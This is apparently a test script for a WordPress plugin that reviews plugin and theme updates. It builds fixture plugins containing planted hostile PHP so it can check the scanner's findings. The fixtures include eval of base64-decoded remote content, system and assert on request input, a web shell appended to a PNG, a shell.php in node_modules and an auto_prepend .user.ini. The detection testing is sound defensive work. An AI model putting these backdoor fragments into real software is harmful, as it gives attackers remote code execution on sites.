<?php
/**
 * Engine checks. Builds an installed and an uploaded copy of a small plugin in a temporary
 * folder (the uploaded one with planted problems), runs the review and checks what it finds.
 *
 * Run inside any WordPress with Patchmark active:
 *     wp eval-file tests/check.php
 *
 * The suspicious code is written at test time, so it never sits in the repository as PHP.
 *
 * @package Patchmark
 */

// phpcs:ignoreFile -- Test script.

use ClearanceClarence\Patchmark\CodeScan;
use ClearanceClarence\Patchmark\Integrity;
use ClearanceClarence\Patchmark\Markdown;
use ClearanceClarence\Patchmark\Package;
use ClearanceClarence\Patchmark\Report;

$pass = 0;
$fail = 0;
$t    = static function ( $name, $ok, $extra = '' ) use ( &$pass, &$fail ) {
	$ok ? ++$pass : ++$fail;
	echo ( $ok ? 'PASS  ' : 'FAIL  ' ) . $name . ( $ok || '' === $extra ? '' : "\n      " . print_r( $extra, true ) ) . "\n";
};

$root = trailingslashit( get_temp_dir() ) . 'patchmark-check-' . wp_generate_password( 6, false );
$put  = static function ( $base, $files ) {
	foreach ( $files as $rel => $body ) {
		wp_mkdir_p( dirname( "$base/$rel" ) );
		file_put_contents( "$base/$rel", $body );
	}
};

$header = static function ( $version, $author, $extra = '' ) {
	return "<?php\n/**\n * Plugin Name: Check Shop\n * Version: $version\n * Author: $author\n * Requires PHP: 7.4\n$extra */\nrequire __DIR__ . '/src/cart.php';\n";
};
$cart_v1 = "<?php\nnamespace CheckShop;\nclass Cart {\n\tpublic function add( \$id ) { do_action( 'check_shop_add', \$id ); }\n\tpublic function remove( \$id ) { do_action( 'check_shop_remove', \$id ); }\n\tprivate function secret() {}\n}\nfunction legacy() {}\n";
$cart_v2 = "<?php\nnamespace CheckShop;\nclass Cart {\n\tpublic function add( \$id ) { do_action( 'check_shop_add', \$id ); }\n\tpublic function clear() { do_action( 'check_shop_cleared' ); }\n\tprivate function other() {}\n}\nadd_action( 'rest_api_init', function () { register_rest_route( 'check/v1', '/cart/(?P<id>\\d+)', array() ); } );\n";

$put(
	"$root/installed/check-shop",
	array(
		'check-shop.php' => $header( '1.0.0', 'Kari' ),
		'src/cart.php'   => $cart_v1,
		'notes.txt'      => "one\ntwo\n",
		'style.css'      => "a { b: c; }\n",
		'readme.txt'     => "=== Check Shop ===\nStable tag: 1.0.0\n\n== Changelog ==\n\n= 1.0.0 =\n* First.\n",
	)
);
$put(
	"$root/upload/check-shop",
	array(
		'check-shop.php'    => $header( '1.1.0', 'Someone Else', " * Update URI: https://updates.example.net/check-shop\n" ),
		'src/cart.php'      => $cart_v2,
		'docs/notes.txt'    => "one\ntwo\n",
		'style.css'         => "a { b: c; }   \r\n",
		'src/sync.php'      => "<?php\n// A comment that says eval( and exec( is fine.\n\$db->exec( 'x' );\n\$x = wp_remote_get( 'https://cdn.example-bad.net/p' );\n" . 'eval( base64_decode( $x ) );' . "\n" . 'include $_GET["f"];' . "\n",
		'images/thumb.php'  => "<?php echo 1;\n",
		'.user.ini'         => "auto_prepend_file=x\n",
		'readme.txt'        => "=== Check Shop ===\nStable tag: 1.1.0\n\n== Changelog ==\n\n= 1.1.0 =\n* New `clear()`.\n\n= 1.0.1 =\n* Fix.\n\n= 1.0.0 =\n* First.\n\n== Upgrade Notice ==\n\n= 1.1.0 =\nRead this.\n",
	)
);

$r = Report::build( array( 'new' => "$root/upload/check-shop", 'old' => "$root/installed/check-shop", 'folder' => 'check-shop' ) );
$ids = wp_list_pluck( $r['findings'], 'severity', 'id' );
$by  = array();
foreach ( $r['files'] as $f ) {
	$by[ $f['path'] ] = $f;
}

$t( 'counts', array( 'added' => 3, 'removed' => 0, 'renamed' => 1, 'modified' => 3, 'whitespace' => 1, 'unchanged' => 0 ) == $r['counts'], $r['counts'] );
$t( 'rename detected', 'renamed' === $by['docs/notes.txt']['status'] && 'notes.txt' === $by['docs/notes.txt']['oldPath'] );
$t( 'whitespace-only detected', 'whitespace' === $by['style.css']['status'] );
$t( 'contents attached', isset( $by['src/cart.php']['old'], $by['src/cart.php']['new'] ) );
$t( 'author change', 'warn' === ( $ids['author'] ?? '' ) );
$t( 'update URI change', 'danger' === ( $ids['update-uri'] ?? '' ) );
$t( 'server config file', 'danger' === ( $ids['server-config'] ?? '' ) );
$t( 'PHP in asset folder', 'warn' === ( $ids['php-in-assets'] ?? '' ) );
$t( 'eval with decode', 'danger' === ( $ids['code-eval'] ?? '' ) );
$t( 'include from request', 'danger' === ( $ids['code-include_input'] ?? '' ) );
$t( 'new host', isset( $ids['hosts'] ) );
$t( 'method call named exec is not a shell command', ! isset( $ids['code-shell'] ) );
$t( 'removed API', array( 'CheckShop\\legacy' ) === ( (array) $r['api']['removed'] )['functions'] && array( 'CheckShop\\Cart::remove' ) === ( (array) $r['api']['removed'] )['methods'] );
$t( 'added API', array( 'CheckShop\\Cart::clear' ) === ( (array) $r['api']['added'] )['methods'] && array( '/check/v1/cart/(?P<id>\\d+)' ) === ( (array) $r['api']['added'] )['routes'] );
$t( 'private methods ignored', false === strpos( wp_json_encode( $r['api'] ), 'secret' ) );
$t( 'changelog between versions', array( '1.1.0', '1.0.1' ) === wp_list_pluck( $r['changelog']['entries'], 'version' ), $r['changelog'] );
$t( 'upgrade notice', 'Read this.' === $r['changelog']['notice'] );

// Downgrade: the entries given up come from the installed readme.
$down = Report::build( array( 'new' => "$root/installed/check-shop", 'old' => "$root/upload/check-shop", 'folder' => 'check-shop' ) );
$t( 'downgrade finding', isset( wp_list_pluck( $down['findings'], 'severity', 'id' )['downgrade'] ) );
$t( 'downgrade changelog', true === $down['changelog']['downgrade'] && array( '1.1.0', '1.0.1' ) === wp_list_pluck( $down['changelog']['entries'], 'version' ), $down['changelog'] );

// Identical copies.
$same = Report::build( array( 'new' => "$root/installed/check-shop", 'old' => "$root/installed/check-shop", 'folder' => 'check-shop' ) );
$t( 'identical copies', array() === $same['files'] && 5 === $same['counts']['unchanged'] );

// Scanner details.
$scan = CodeScan::scan( "<?php\n\$a = `id`;\n\\exec( 'ls' );\nunserialize( \$_COOKIE['x'] );\n", 'x.php' );
$t( 'backticks and namespaced exec', array( 2, 3 ) === $scan['signals']['shell'], $scan['signals'] );
$t( 'unserialize of input', array( 4 ) === $scan['signals']['unserialize_input'] );
$t( 'documentation hosts ignored', array() === CodeScan::hosts( 'see https://developer.wordpress.org/x and https://www.php.net/y' ) );


// More signals.
$ids  = static function ( $report ) {
	return wp_list_pluck( $report['findings'], 'id' );
};
$put( "$root/s1/sig", array( 'sig.php' => "<?php\n/**\n * Plugin Name: Sig\n * Version: 1.0\n */\n" ) );
$put(
	"$root/s2/sig",
	array(
		'sig.php'    => "<?php\n/**\n * Plugin Name: Sig\n * Version: 1.1\n */\n" .
			"wp_schedule_event( time(), 'hourly', 'sig_sync' );\n" .
			"\$sql = \"CREATE TABLE {\$wpdb->prefix}sig_log ( id int )\";\n" .
			"add_menu_page( 'Sig', 'Sig', 'manage_options', 'sig-admin', 'cb' );\n" .
			"get_role( 'editor' )->add_cap( 'manage_options' );\n" .
			"\$f = " . '"\x65\x76\x61\x6c\x28\x24\x5f\x50";' . "\n",
		'js/track.js' => "navigator.sendBeacon( '/collect', data );\n",
	)
);
$sig = Report::build( array( 'old' => "$root/s1/sig", 'new' => "$root/s2/sig", 'folder' => 'sig' ) );
$got = $ids( $sig );
foreach ( array( 'surface-cron', 'surface-tables', 'surface-admin_pages', 'code-capability', 'code-obfuscated', 'code-beacon' ) as $want ) {
	$t( "finding $want", in_array( $want, $got, true ), $got );
}
$added = (array) $sig['api']['added'];
$t( 'api added kinds', array( 'sig_sync' ) === $added['cron'] && array( 'sig_log' ) === $added['tables'] && array( 'sig-admin' ) === $added['admin_pages'] && array( 'manage_options' ) === $added['capabilities'], $added );

// A hostile update: every trick here used to pass without a finding.
$put( "$root/b1/bad", array( 'bad.php' => "<?php\n/**\n * Plugin Name: Bad\n * Version: 1.0\n */\n", '.git/config' => "[core]\n" ) );
$put(
	"$root/b2/bad",
	array(
		'bad.php'                 => "<?php\n/**\n * Plugin Name: Bad\n * Version: 1.1\n */\n" .
			"include __DIR__ . '/assets/logo.png';\n" .
			"\$f = 'sys' . 'tem';\n\$f( \$_GET['c'] );\n" .
			"call_user_func( 'assert', \$_POST['x'] );\n" .
			"call_user_func( \$_POST['fn'], 1 );\n" .
			"\$x = file_get_contents( 'http://185.220.101.7/p.txt' );\n" .
			"\$_GET['a']( \$_GET['b'] );\n" .
			"\$h = fopen( __DIR__ . '/x', 'w' ); fwrite( \$h, \$x );\n" .
			"\$ok = \$callback( \$value ) && 'a' . 'b' && file_get_contents( __DIR__ . '/x.json' ) && include __DIR__ . '/views/row.php';\n",
		'assets/logo.png'         => "\x89PNG\r\n\x1a\n\0\0" . '<?php ev' . 'al( $_POST["z"] );',
		'node_modules/x/shell.php' => '<?php sys' . 'tem( $_GET["z"] );',
		'.idea/w.php'             => "<?php echo 1;\n",
		'docs/howto.md'           => "Use `<?php echo 1; ?>` in a template.\n",
	)
);
$bad   = Report::build( array( 'old' => "$root/b1/bad", 'new' => "$root/b2/bad", 'folder' => 'bad' ) );
$got   = $ids( $bad );
$paths = wp_list_pluck( $bad['files'], 'path' );
$t( 'folders named like clutter are compared in the new copy', in_array( 'node_modules/x/shell.php', $paths, true ) && in_array( '.idea/w.php', $paths, true ), $paths );
$t( 'clutter only in the installed copy is left out', ! in_array( '.git/config', $paths, true ) && 0 === $bad['counts']['removed'], $paths );
foreach ( array( 'code-embedded', 'code-include_odd', 'code-input_call', 'code-variable_call', 'code-obfuscated', 'code-dynamic', 'code-remote', 'code-writes', 'code-shell', 'hosts-ip' ) as $want ) {
	$t( "finding $want", in_array( $want, $got, true ), $got );
}
$refs = array();
foreach ( $bad['findings'] as $f ) {
	$refs[ $f['id'] ] = $f['refs'];
}
$t( 'embedded PHP points at the image', 'assets/logo.png' === $refs['code-embedded'][0]['path'] && 1 === count( $refs['code-embedded'] ), $refs['code-embedded'] );
$t( 'request-named calls are counted once each', array( 10, 12 ) === $refs['code-input_call'][0]['lines'], $refs['code-input_call'] );
$t( 'a plain callback, a local file and a PHP include are fine', array( 8 ) === $refs['code-variable_call'][0]['lines'] && array( 6 ) === $refs['code-include_odd'][0]['lines'] && array( 7 ) === $refs['code-obfuscated'][0]['lines'], array( $refs['code-variable_call'], $refs['code-include_odd'], $refs['code-obfuscated'] ) );
$t( 'private and loopback addresses are not reported', array() === CodeScan::hosts( 'http://127.0.0.1/x http://192.168.1.4/y http://10.0.0.2/z' ) && array( '8.8.4.4' => 1 ) === CodeScan::hosts( 'http://8.8.4.4/x' ) );

// REST: who may do what.
wp_set_current_user( 0 );
do_action( 'rest_api_init' );
$call = static function ( $route, $params ) {
	$request = new WP_REST_Request( 'POST', '/patchmark/v1/' . $route );
	$request->set_body_params( $params );
	return rest_get_server()->dispatch( $request );
};
$t( 'REST refuses visitors', 401 === $call( 'review', array( 'source' => 'demo' ) )->get_status() && 401 === $call( 'integrity', array( 'plugin' => 'a/a.php' ) )->get_status() && 401 === $call( 'preferences', array( 'theme' => 'dark' ) )->get_status() );
$sub = wp_insert_user( array( 'user_login' => 'pmk_check_' . wp_generate_password( 6, false ), 'user_pass' => wp_generate_password(), 'role' => 'subscriber' ) );
wp_set_current_user( $sub );
$t( 'REST refuses users who cannot update plugins', 403 === $call( 'review', array( 'source' => 'demo' ) )->get_status() && 403 === $call( 'integrity', array( 'plugin' => 'a/a.php' ) )->get_status() );
$t( 'REST saves the theme for any user', 200 === $call( 'preferences', array( 'theme' => 'dark' ) )->get_status() && 'dark' === get_user_meta( $sub, 'patchmark_theme', true ) );
require_once ABSPATH . 'wp-admin/includes/user.php';
wp_delete_user( $sub );
$admins = get_users( array( 'role' => 'administrator', 'number' => 1, 'fields' => 'ID' ) );
wp_set_current_user( $admins ? (int) $admins[0] : 0 );
$t( 'REST rejects path tricks and unknown plugins', 400 === $call( 'integrity', array( 'plugin' => '../../wp-config.php' ) )->get_status() && 404 === $call( 'integrity', array( 'plugin' => 'no-such/plugin.php' ) )->get_status() );
wp_set_current_user( 0 );

// Themes.
$put( "$root/t1/check-theme", array( 'style.css' => "/*\nTheme Name: Check Theme\nVersion: 1.0\nAuthor: Kari\n*/\n", 'index.php' => "<?php\n" ) );
$put( "$root/t2/check-theme", array( 'style.css' => "/*\nTheme Name: Check Theme\nVersion: 2.0\nAuthor: Kari\nTemplate: no-such-parent-theme\n*/\n", 'index.php' => "<?php\n" ) );
$theme = Report::build( array( 'type' => 'theme', 'old' => "$root/t1/check-theme", 'new' => "$root/t2/check-theme", 'folder' => 'check-theme' ) );
$t( 'theme versions from style.css', '1.0' === $theme['plugin']['oldVersion'] && '2.0' === $theme['plugin']['newVersion'], $theme['plugin'] );
$t( 'missing parent theme is serious', in_array( 'parent-missing', $ids( $theme ), true ), $ids( $theme ) );
$t( 'theme header rows', in_array( 'Template', wp_list_pluck( $theme['headers'], 'key' ), true ) );

// Modes and labels.
$int = Report::build( array( 'mode' => 'integrity', 'old' => "$root/installed/check-shop", 'new' => "$root/upload/check-shop", 'folder' => 'check-shop' ) );
$t( 'integrity labels', 'WordPress.org' === $int['labels']['old'] && 'Installed' === $int['labels']['new'] );
$t( 'integrity has no changelog', null === $int['changelog'] );
$t( 'integrity flags changed PHP', in_array( 'integrity-php', $ids( $int ), true ), $ids( $int ) );

// Checksums.
$sums = array();
foreach ( ( new Package( "$root/installed/check-shop" ) )->files() as $rel => $info ) {
	$sums[ $rel ] = array(
		'md5'    => array( $info['hash'] ),
		'sha256' => array(),
	);
}
$base = array_fill_keys( array( 'modified', 'added', 'missing' ), array() ) + array(
	'status'  => '',
	'checked' => 0,
	'more'    => 0,
);
$ok   = Integrity::compare( $base, $sums, new Package( "$root/installed/check-shop" ) );
$t( 'checksums match', 'ok' === $ok['status'] && count( $sums ) === $ok['checked'], $ok );
$sums['readme.txt']['md5'] = array( str_repeat( '0', 32 ) );
$sums['gone.php']          = array( 'md5' => array( 'x' ), 'sha256' => array() );
$put( "$root/installed/check-shop", array( 'new.php' => "<?php\n" ) );
$sums['style.css'] = array( 'md5' => array( $sums['style.css']['md5'][0] ), 'sha256' => array( str_repeat( '0', 64 ) ) );
$sha = Integrity::compare( $base, $sums, new Package( "$root/installed/check-shop" ) );
$t( 'SHA-256 decides when WordPress.org has it', in_array( 'style.css', $sha['modified'], true ), $sha );
$sums['style.css']['sha256'] = array( hash_file( 'sha256', "$root/installed/check-shop/style.css" ) );
$bad = Integrity::compare( $base, $sums, new Package( "$root/installed/check-shop" ) );
$t( 'checksums find modified, added and missing', 'changed' === $bad['status'] && array( 'readme.txt' ) === $bad['modified'] && array( 'new.php' ) === $bad['added'] && array( 'gone.php' ) === $bad['missing'], $bad );

// Markdown for WP-CLI.
$md = Markdown::report( $sig, true );
$t( 'markdown has findings and a diff', false !== strpos( $md, '## Findings' ) && false !== strpos( $md, "--- /dev/null\n+++ b/js/track.js\n@@ -0,0 +1 @@" ), $md );
$t( 'unified diff hunk', "@@ -1,3 +1,3 @@\n a\n-b\n+B\n c\n" === Markdown::unified( "a\nb\nc\n", "a\nB\nc\n" ), Markdown::unified( "a\nb\nc\n", "a\nB\nc\n" ) );

// The sample review.
$demo = ClearanceClarence\Patchmark\Demo::report();
$t( 'sample review builds and cleans up', is_array( $demo ) && ! empty( $demo['demo'] ) && count( $demo['files'] ) >= 20 && in_array( 'sample-shop/cart', (array) $demo['api']['added']->blocks ?? array(), true ) && ! preg_grep( '/patchmark-(?!check-)/', (array) glob( get_temp_dir() . 'patchmark-*' ) ), is_wp_error( $demo ) ? $demo->get_error_message() : $demo['counts'] );
$t( 'sample review has serious findings', in_array( 'update-uri', $ids( $demo ), true ) || 2 <= count( array_keys( wp_list_pluck( $demo['findings'], 'severity' ), 'danger', true ) ), $ids( $demo ) );

// Temporary folders.
$stale = trailingslashit( get_temp_dir() ) . 'patchmark-' . wp_generate_password( 12, false, false );
wp_mkdir_p( $stale );
touch( $stale, time() - 2 * HOUR_IN_SECONDS );
$fresh = ClearanceClarence\Patchmark\Remote::temp_dir();
$t( 'stale temporary folders are swept, fresh ones kept', ! is_dir( $stale ) && is_dir( $fresh ) );
ClearanceClarence\Patchmark\Remote::cleanup_all();
$t( 'temporary folders are removed at the end of the request', ! is_dir( $fresh ) );

// The update log: real upgrader runs against a plugin and a theme made for the test.
require_once ABSPATH . 'wp-admin/includes/class-wp-upgrader.php';
require_once ABSPATH . 'wp-admin/includes/plugin.php';
require_once ABSPATH . 'wp-admin/includes/file.php';
$Log  = 'ClearanceClarence\Patchmark\Log';
$zip  = static function ( $dir, $file ) {
	$z = new ZipArchive();
	$z->open( $file, ZipArchive::CREATE | ZipArchive::OVERWRITE );
	$it = new RecursiveIteratorIterator( new RecursiveDirectoryIterator( $dir, FilesystemIterator::SKIP_DOTS ) );
	foreach ( $it as $f ) {
		$z->addFile( (string) $f, basename( $dir ) . '/' . substr( (string) $f, strlen( $dir ) + 1 ) );
	}
	$z->close();
	return $file;
};
$slug = 'pmk-log-' . strtolower( wp_generate_password( 6, false ) );
$pfile = "$slug/$slug.php";
$plug = static function ( $version, $extra = '' ) {
	return "<?php\n/**\n * Plugin Name: Log Shop\n * Version: $version\n */\n$extra";
};
$readme = static function ( $version ) {
	return "=== Log Shop ===\nStable tag: $version\n\n== Changelog ==\n\n= 1.2.0 =\n* Faster cart.\n\n= 1.1.0 =\n* New checkout.\n\n= 1.0.0 =\n* First.\n";
};
$put( WP_PLUGIN_DIR . "/$slug", array( "$slug.php" => $plug( '1.0.0' ), 'readme.txt' => $readme( '1.0.0' ), 'old.txt' => "x\n" ) );
$put( "$root/z11/$slug", array( "$slug.php" => $plug( '1.1.0', "\$x = ev" . "al( base64_decode( \$_POST['p'] ) );\n" ), 'readme.txt' => $readme( '1.1.0' ), 'inc/new.php' => "<?php\n" ) );
$put( "$root/z12/$slug", array( "$slug.php" => $plug( '1.2.0' ), 'readme.txt' => $readme( '1.2.0' ), 'inc/new.php' => "<?php\n" ) );
$z11 = $zip( "$root/z11/$slug", "$root/$slug-1.1.0.zip" );
$z12 = $zip( "$root/z12/$slug", "$root/$slug-1.2.0.zip" );
file_put_contents( "$root/broken.zip", 'not a zip' );

$offer = static function ( $package, $version ) use ( $pfile, $slug ) {
	$u = get_site_transient( 'update_plugins' );
	$u = is_object( $u ) ? $u : new stdClass();
	$u->response            = isset( $u->response ) ? (array) $u->response : array();
	$u->response[ $pfile ] = (object) array( 'slug' => $slug, 'plugin' => $pfile, 'new_version' => $version, 'package' => $package );
	set_site_transient( 'update_plugins', $u );
};
$mails = array();
add_filter( 'pre_wp_mail', static function ( $pre, $atts ) use ( &$mails ) { $mails[] = $atts; return true; }, 10, 2 );
$Log::install();
$Log::clear();
$Log::set_notify( true );
$run = static function () use ( $pfile ) {
	wp_clean_plugins_cache( false );
	return ( new Plugin_Upgrader( new Automatic_Upgrader_Skin() ) )->upgrade( $pfile );
};

$offer( "$root/broken.zip", '1.1.0' );
$run();
$t( 'a failed update leaves no record', 0 === $Log::query()['total'] && '1.0.0' === get_plugin_data( WP_PLUGIN_DIR . "/$pfile" )['Version'] );

$offer( $z11, '1.1.0' );
$ok   = $run();
$list = $Log::query();
$row  = $list['items'][0] ?? array();
$t( 'an update is recorded once it is installed', true === $ok && 1 === $list['total'] && 'Log Shop' === $row['name'] && '1.0.0' === $row['oldVersion'] && '1.1.0' === $row['newVersion'] && 'plugin' === $row['type'] && $slug === $row['slug'], $row );
$t( 'the record counts findings and changed files', 1 <= $row['danger'] && 4 === $row['files'] && 'cli' === $row['source'], $row );
$full = $Log::get( $row['id'] );
$t( 'the record keeps findings, files and the changelog, but no file contents', in_array( 'code-eval', wp_list_pluck( $full['detail']['findings'], 'id' ), true ) && array( 'path' => 'old.txt', 'status' => 'removed' ) === current( wp_list_filter( $full['detail']['files'], array( 'path' => 'old.txt' ) ) ) && '1.1.0' === $full['detail']['changelog']['entries'][0]['version'] && false === strpos( wp_json_encode( $full ), 'base64_decode( $_POST' ), $full['detail'] );
$t( 'serious findings are emailed to the admin, with a link to the record', 1 === count( $mails ) && false !== strpos( $mails[0]['subject'], 'Log Shop' ) && false !== strpos( $mails[0]['message'], 'entry=' . $row['id'] ) && false !== strpos( $mails[0]['message'], "$slug.php:6" ), $mails );

$Log::set_notify( false );
$mails = array();
$put( WP_PLUGIN_DIR . "/$slug", array( "$slug.php" => $plug( '1.0.0' ) ) );
$offer( $z11, '1.1.0' );
$run();
$t( 'no email when it is turned off', array() === $mails && 2 === $Log::query()['total'] );
$Log::set_notify( true );

$offer( $z12, '1.2.0' );
$run();
$clean = $Log::query()['items'][0];
$t( 'a clean update is recorded without an email', '1.2.0' === $clean['newVersion'] && 0 === $clean['danger'] && array() === $mails, $clean );

( new Plugin_Upgrader( new Automatic_Upgrader_Skin() ) )->install( $z11, array( 'overwrite_package' => true ) );
$t( 'an install over the installed copy is recorded (a downgrade here)', 4 === $Log::query()['total'] && '1.1.0' === $Log::query()['items'][0]['newVersion'] && '1.2.0' === $Log::query()['items'][0]['oldVersion'], $Log::query()['items'][0] );

$fresh_slug = $slug . '-new';
$put( "$root/fresh/$fresh_slug", array( "$fresh_slug.php" => $plug( '1.0.0' ) ) );
( new Plugin_Upgrader( new Automatic_Upgrader_Skin() ) )->install( $zip( "$root/fresh/$fresh_slug", "$root/$fresh_slug.zip" ) );
$t( 'a first install is not an update', 4 === $Log::query()['total'] && is_dir( WP_PLUGIN_DIR . "/$fresh_slug" ) );

// A theme.
$tslug = $slug . '-theme';
$style = static function ( $version ) { return "/*\nTheme Name: Log Theme\nVersion: $version\n*/\n"; };
$put( get_theme_root() . "/$tslug", array( 'style.css' => $style( '1.0' ), 'index.php' => "<?php\n" ) );
$put( "$root/t/$tslug", array( 'style.css' => $style( '2.0' ), 'index.php' => "<?php\n// new\n" ) );
$tz = $zip( "$root/t/$tslug", "$root/$tslug.zip" );
wp_clean_themes_cache();
$tu = get_site_transient( 'update_themes' );
$tu = is_object( $tu ) ? $tu : new stdClass();
$tu->response = isset( $tu->response ) ? (array) $tu->response : array();
$tu->response[ $tslug ] = array( 'theme' => $tslug, 'new_version' => '2.0', 'package' => $tz, 'url' => '' );
set_site_transient( 'update_themes', $tu );
( new Theme_Upgrader( new Automatic_Upgrader_Skin() ) )->upgrade( $tslug );
$theme = $Log::query()['items'][0];
$t( 'a theme update is recorded', 'theme' === $theme['type'] && 'Log Theme' === $theme['name'] && '1.0' === $theme['oldVersion'] && '2.0' === $theme['newVersion'], $theme );

// REST and limits.
$admins = get_users( array( 'role' => 'administrator', 'number' => 1, 'fields' => 'ID' ) );
$get    = static function ( $method, $route, $params = array() ) {
	$request = new WP_REST_Request( $method, '/patchmark/v1/' . $route );
	'GET' === $method ? $request->set_query_params( $params ) : $request->set_body_params( $params );
	return rest_get_server()->dispatch( $request );
};
wp_set_current_user( 0 );
$t( 'the log is closed to visitors', 401 === $get( 'GET', 'log' )->get_status() && 401 === $get( 'DELETE', 'log' )->get_status() && 401 === $get( 'GET', 'log/' . $row['id'] )->get_status() && 401 === $get( 'POST', 'settings', array( 'notify' => false ) )->get_status() );
wp_set_current_user( (int) $admins[0] );
$page = $get( 'GET', 'log', array( 'per_page' => 2 ) )->get_data();
$t( 'REST pages the log, newest first, with counts for the whole log', 5 === $page['total'] && 3 === $page['serious'] && 0 === $page['auto'] && 2 === count( $page['items'] ) && 'theme' === $page['items'][0]['type'] && ! isset( $page['items'][0]['detail'] ), $page );
$t( 'REST returns one record with details, and 404 for a missing one', 'code-eval' === $get( 'GET', 'log/' . $row['id'] )->get_data()['detail']['findings'][0]['id'] && 404 === $get( 'GET', 'log/999999' )->get_status() );
$t( 'REST saves the email setting', false === $get( 'POST', 'settings', array( 'notify' => false ) )->get_data()['notify'] && false === $Log::notify() && true === $get( 'POST', 'settings', array( 'notify' => true ) )->get_data()['notify'] );
$t( 'a full comparison is refused for plugins that are not from WordPress.org', 404 === $get( 'POST', 'review', array( 'source' => 'entry', 'entry' => $theme['id'] ) )->get_status() );
add_filter( 'patchmark_log_keep', static function () { return 3; } );
$Log::prune();
$t( 'old records are removed past the limit', 3 === $Log::query()['total'] && $theme['id'] === $Log::query()['items'][0]['id'] );
remove_all_filters( 'patchmark_log_keep' );
add_filter( 'patchmark_record_updates', '__return_false' );
$put( WP_PLUGIN_DIR . "/$slug", array( "$slug.php" => $plug( '1.0.0' ) ) );
$offer( $z12, '1.2.0' );
$run();
$t( 'recording can be turned off with a filter', 3 === $Log::query()['total'] && '1.2.0' === get_plugin_data( WP_PLUGIN_DIR . "/$pfile" )['Version'] );
remove_all_filters( 'patchmark_record_updates' );
$t( 'REST empties the log', 0 === $get( 'DELETE', 'log' )->get_data()['total'] && 0 === $Log::query()['total'] );
wp_set_current_user( 0 );

// Updates checked ahead of time, and "don't flag this again".
$Pre    = 'ClearanceClarence\Patchmark\Precheck';
$Ignore = 'ClearanceClarence\Patchmark\Ignore';
$calls  = 0;
add_filter(
	'pre_http_request',
	static function ( $pre, $args, $url ) use ( &$calls, $slug, $z11, $z12 ) {
		if ( 0 !== strpos( $url, "https://downloads.wordpress.org/plugin/$slug." ) ) {
			return $pre;
		}
		++$calls;
		copy( false !== strpos( $url, '1.2.0' ) ? $z12 : $z11, $args['filename'] );
		return array( 'headers' => array(), 'body' => '', 'response' => array( 'code' => 200, 'message' => 'OK' ), 'cookies' => array(), 'filename' => $args['filename'] );
	},
	1,
	3
);
$only = static function ( $package, $version ) use ( $pfile, $slug ) {
	$u           = new stdClass();
	$u->response = array( $pfile => (object) array( 'slug' => $slug, 'plugin' => $pfile, 'new_version' => $version, 'package' => $package ) );
	return $u;
};
$fixtures = array( 'site_transient_update_plugins', 'pre_site_transient_update_plugins' );
$now      = null;
add_filter( 'pre_site_transient_update_plugins', static function () use ( &$now ) { return $now ?? false; }, 9999 );
$put( WP_PLUGIN_DIR . "/$slug", array( "$slug.php" => $plug( '1.0.0' ), 'readme.txt' => $readme( '1.0.0' ) ) );
wp_clean_plugins_cache( false );
$mails = array(); // Still collected by the filter added for the update log above.
$Pre::set_enabled( true );
$Pre::reset();
wp_clear_scheduled_hook( $Pre::HOOK );
delete_site_transient( $Pre::LOCK );

$now = $only( 'https://updates.example.com/log-shop.zip', '1.1.0' );
$Pre::run();
$flag = $Pre::flags()[ $pfile ] ?? array();
$t( 'a package that is not from WordPress.org is not downloaded ahead of time', 'unchecked' === ( $flag['state'] ?? '' ) && 0 === $calls && '' === $Pre::sentence( $flag ), $flag );

$now = $only( "https://downloads.wordpress.org/plugin/$slug.1.1.0.zip", '1.1.0' );
$Pre::reset();
$Pre::schedule( $now );
$t( 'new update data schedules a background check', false !== wp_next_scheduled( $Pre::HOOK ) );
wp_clear_scheduled_hook( $Pre::HOOK );
$ran  = $Pre::run();
$flag = $Pre::flags()[ $pfile ] ?? array();
$t( 'an update on offer is checked before it is installed', 1 === $ran && 1 === $calls && 'danger' === $flag['state'] && $flag['danger'] >= 1 && '1.1.0' === $flag['version'] && '1.0.0' === get_plugin_data( WP_PLUGIN_DIR . "/$pfile" )['Version'], $flag );
$t( 'the flag says what was found', false !== strpos( $Pre::sentence( $flag ), 'serious' ) );
$t( 'serious findings in an update on offer are emailed once, with a link to its review', 1 === count( $mails ) && false !== strpos( $mails[0]['subject'], 'before updating Log Shop to 1.1.0' ) && false !== strpos( $mails[0]['message'], 'review=update' ) && false !== strpos( $mails[0]['message'], 'not been installed' ), $mails );
$Pre::schedule( $now );
$again = $Pre::run();
$t( 'a checked update is not downloaded, scheduled or emailed again', 0 === $again && 1 === $calls && 1 === count( $mails ) && false === wp_next_scheduled( $Pre::HOOK ) );

wp_set_current_user( (int) $admins[0] );
ob_start();
ClearanceClarence\Patchmark\Updates::rows();
ClearanceClarence\Patchmark\Updates::link( array(), $now->response[ $pfile ] );
$html = ob_get_clean();
$t( 'the Plugins screen shows the flag next to the update', false !== strpos( $html, 'pmk-flag is-danger' ) && false !== strpos( $html, 'serious' ) && false !== strpos( $html, 'Review the changes first' ), $html );
ob_start();
ClearanceClarence\Patchmark\Updates::notice();
$html = ob_get_clean();
$t( 'Dashboard › Updates gets a notice for the flagged update', false !== strpos( $html, 'notice-error' ) && false !== strpos( $html, 'Log Shop 1.1.0' ) && false !== strpos( $html, 'review=update' ), $html );

// Setting the finding aside for this plugin.
$t( 'header findings cannot be set aside', ! $Ignore::allowed( 'header-update-uri' ) && $Ignore::allowed( 'code-eval' ) && 400 === $get( 'POST', 'ignore', array( 'plugin' => $slug, 'id' => 'header-update-uri', 'ignored' => true ) )->get_status() && 400 === $get( 'POST', 'ignore', array( 'plugin' => '../x', 'id' => 'code-eval', 'ignored' => true ) )->get_status() );
$res = $get( 'POST', 'ignore', array( 'plugin' => $slug, 'id' => 'code-eval', 'ignored' => true ) );
$t( 'REST sets a finding aside and has the updates checked again', array( 'code-eval' ) === $res->get_data()['ignored'] && array() === $Pre::flags() && false !== wp_next_scheduled( $Pre::HOOK ), $res->get_data() );
wp_clear_scheduled_hook( $Pre::HOOK );
$Pre::run();
$flag = $Pre::flags()[ $pfile ] ?? array();
$set  = Report::build( array( 'old' => WP_PLUGIN_DIR . "/$slug", 'new' => "$root/z11/$slug", 'folder' => $slug ) );
$eval = current( wp_list_filter( $set['findings'], array( 'id' => 'code-eval' ) ) );
$t( 'a finding set aside becomes a note in reviews, and no longer raises the flag', true === $eval['ignored'] && 'info' === $eval['severity'] && 'danger' === $eval['was'] && 0 === $flag['danger'] && 'danger' !== $flag['state'] && 1 === count( $mails ), array( $eval, $flag ) );
$other = Report::build( array( 'old' => "$root/b1/bad", 'new' => "$root/b2/bad", 'folder' => 'bad' ) );
